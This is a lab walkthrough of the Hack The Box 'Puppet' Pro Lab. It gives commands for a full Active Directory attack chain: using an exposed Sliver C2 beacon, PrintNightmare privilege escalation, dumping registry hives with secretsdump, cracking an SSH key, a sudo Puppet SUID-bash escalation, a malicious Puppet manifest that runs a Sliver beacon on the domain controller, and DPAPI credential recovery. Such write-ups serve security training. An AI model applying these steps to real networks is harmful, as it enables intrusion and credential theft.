# HTB Puppet Pro Lab — Write-up

**Author:** cyber13  
**Platform:** Hack The Box  
**Difficulty:** Pro / Advanced  
**Focus:** Active Directory | Windows | Linux | Sliver C2 | Privilege Escalation

> This repository documents my authorized assessment of the HTB Puppet Pro Lab. Sensitive credentials, hashes, and complete flag values are intentionally redacted.

## Table of Contents

- [Overview](#overview)
- [Lab Architecture](#lab-architecture)
- [Attack Chain](#attack-chain)
- [1. Initial Access — Sleep](#1-initial-access--sleep)
- [2. Windows Privilege Escalation — Nightmare](#2-windows-privilege-escalation--nightmare)
- [3. Lateral Movement — Dance](#3-lateral-movement--dance)
- [4. Domain Controller Compromise — Puppet Master](#4-domain-controller-compromise--puppet-master)
- [Tools](#tools)
- [Key Findings](#key-findings)
- [Disclaimer](#disclaimer)

## Overview

Puppet is a multi-stage Active Directory lab involving Windows systems, a Linux Puppet Master, service-account abuse, and configuration-management security.

The assessment demonstrates how multiple security weaknesses can be chained to compromise an entire domain.

### Lab Architecture

| Host | IP Address | Operating System | Role |
|---|---|---|---|
| File01 | 172.16.40.50 | Windows | File Server |
| Puppet | 172.16.40.200 | Ubuntu | Puppet Master |
| DC01 | 172.16.40.5 | Windows | Domain Controller |
| Gateway | 10.13.38.33 | — | External access |

## Attack Chain

```text
Anonymous FTP
     |
     v
Exposed Sliver Configuration
     |
     v
Sliver C2 Connection
     |
     v
File01 — Bruce Smith
     |
     v
PrintNightmare
     |
     v
Local Administrator / SYSTEM
     |
     v
Credential Extraction
     |
     v
svc_puppet_win_t1
     |
     v
Puppet Service Process
     |
     v
DC01 IT Share
     |
     v
SSH Private Key Recovery
     |
     v
Puppet Server — SSH Access
     |
     v
Puppet Sudo Misconfiguration
     |
     v
Linux Root
     |
     v
Malicious Puppet Manifest
     |
     v
DC01 — SYSTEM Context
     |
     v
SYSTEM DPAPI Credential Recovery
```

## 1. Initial Access — Sleep

### Anonymous FTP

The first discovery was an anonymously accessible FTP service.

```bash
ftp 10.13.38.33
```

Files discovered:

```text
red_127.0.0.1.cfg
sliver-client_linux
```

Download:

```text
ftp> mget red_127.0.0.1.cfg sliver-client_linux
```

### C2 Port Forwarding

The configuration referenced a localhost-bound Sliver endpoint.

A TCP relay was established:

```bash
sudo socat TCP-LISTEN:31337,reuseaddr,fork TCP:10.13.38.33:31337
```

The Sliver client was started and the existing beacon was accessed.

```text
./sliver-client_linux
beacons
use <BEACON_ID>
interactive
sessions
use <SESSION_ID>
```

**Result:** Initial access to File01 under `PUPPET\bruce.smith`.

## 2. Windows Privilege Escalation — Nightmare

### Enumeration

Puppet-related files were identified:

```text
C:\ProgramData\Puppet\
    puppet-update.exe
    puppet.ps1
```

The Point and Print registry configuration was examined:

```powershell
Get-ItemProperty -Path `
'HKLM:\SOFTWARE\Policies\Microsoft\Windows NT\Printers\PointAndPrint'
```

Important values:

```text
NoWarningNoElevationOnInstall              : 1
RestrictDriverInstallationToAdministrators : 0
```

### PrintNightmare

The vulnerable printer configuration provided an escalation opportunity.

Relevant vulnerability:

- CVE-2021-1675 / CVE-2021-34527
- Print Spooler
- Point and Print policy misconfiguration

The Invoke-Nightmare implementation was used to obtain local administrator privileges.

The resulting account was verified through:

```cmd
net localgroup Administrators
```

A SYSTEM-level context was subsequently established.

### Credential Extraction

The relevant registry hives were collected:

```text
SAM
SECURITY
SYSTEM
```

Offline analysis was performed using Impacket:

```bash
impacket-secretsdump \
  -sam sam.save \
  -security sec.save \
  -system sys.save \
  LOCAL
```

The extracted material included LSA secrets and service-account information.

**Result:** Identification of `svc_puppet_win_t1`.

## 3. Lateral Movement — Dance

### Puppet Service Enumeration

The Puppet service configuration was examined:

```cmd
sc.exe qc puppet
```

The service operated under:

```text
svc_puppet_win_t1@puppet.vl
```

The beacon was migrated into the corresponding service process:

```text
migrate -p <PUPPET_SERVICE_PID>
```

### Domain Share Enumeration

The internal IT share was accessible:

```text
\\dc01.puppet.vl\it
```

The `.ssh` directory contained:

```text
ed25519
ed25519.pub
```

The private key was downloaded for offline analysis.

### SSH Key Passphrase Recovery

```bash
ssh2john ed25519 > ed25519.hash

john ed25519.hash \
  --wordlist=/usr/share/wordlists/rockyou.txt
```

### SSH Access to Puppet

An SSH port forward was established through Sliver:

```text
portfwd add --bind 2222 -r 172.16.40.200:22
```

Connection:

```bash
ssh -i ed25519 \
  -p 2222 \
  'svc_puppet_lin_t1@puppet.vl'@127.0.0.1
```

### Linux Privilege Escalation

Sudo enumeration:

```bash
sudo -l
```

Identified permission:

```text
(ALL) NOPASSWD: /usr/bin/puppet
```

Puppet was abused to modify the SUID permissions of Bash:

```bash
sudo puppet apply -e \
"exec { '/bin/sh -c \"chmod u+s /bin/bash\"': }"

bash -p
```

Verification:

```bash
id
```

**Result:** Root privileges on the Puppet Server.

## 4. Domain Controller Compromise — Puppet Master

### Puppet Manifest Modification

The production manifest directory was prepared:

```bash
mkdir -p /etc/puppet/code/environments/production/manifests
```

The node-specific manifest targeted DC01:

```puppet
node 'dc01.puppet.vl' {
  exec { 'pwned':
    command   => 'C:\\Windows\\System32\\cmd.exe /c \\\\file01.puppet.vl\\files\\update.exe',
    logoutput => true,
  }
}

node default {
  notify { 'This is the default node': }
}
```

### Payload Preparation

A Windows x64 Sliver beacon was generated for the internal C2 endpoint.

```text
generate beacon --mtls <PUPPET_SERVER_IP>:8443 \
  --os windows --arch amd64 --save /tmp/update.exe
```

The executable was placed on the File01 network share:

```text
\\file01.puppet.vl\files\update.exe
```

### Domain Controller Execution

When the Puppet agent processed the updated catalog, it executed the referenced program.

A new beacon appeared from DC01.

**Result:** Successful execution in the Domain Controller's Puppet service context.

### SYSTEM DPAPI Analysis

SharpDPAPI was used for machine-level credential triage:

```text
SharpDPAPI.exe machinetriage
```

The analysis identified a SYSTEM-protected Task Scheduler credential associated with:

```text
PUPPET\root
```

This completed the final objective.

**Final flag:** Redacted.

## Tools

| Tool | Purpose |
|---|---|
| FTP | Anonymous FTP enumeration |
| socat | TCP forwarding |
| Sliver | C2 and session management |
| PowerShell | Windows enumeration |
| PrintNightmare | Windows privilege escalation |
| Impacket | Offline credential analysis |
| John the Ripper | SSH key passphrase recovery |
| SSH | Linux remote access |
| Puppet | Configuration management and privilege escalation |
| SharpDPAPI | DPAPI credential analysis |

## Key Findings

1. Anonymous FTP exposed internal C2 configuration.
2. File01 contained an exploitable Print Spooler configuration.
3. Local privilege escalation exposed service-account credentials.
4. The Puppet service account could access sensitive domain resources.
5. An SSH private key was accessible through an internal network share.
6. Unrestricted sudo access to Puppet allowed Linux root escalation.
7. Puppet Master compromise enabled execution on the Domain Controller.
8. SYSTEM-level DPAPI analysis exposed protected credentials.

## Disclaimer

This walkthrough is based on an authorized Hack The Box lab environment and is intended for educational and cybersecurity research purposes.

Credentials, hashes, and complete flag values have been redacted.

---

**Author:** cyber13  
**Topics:** Active Directory, Red Team, Windows Security, Linux Security, Lateral Movement, Privilege Escalation, Puppet, Sliver C2.
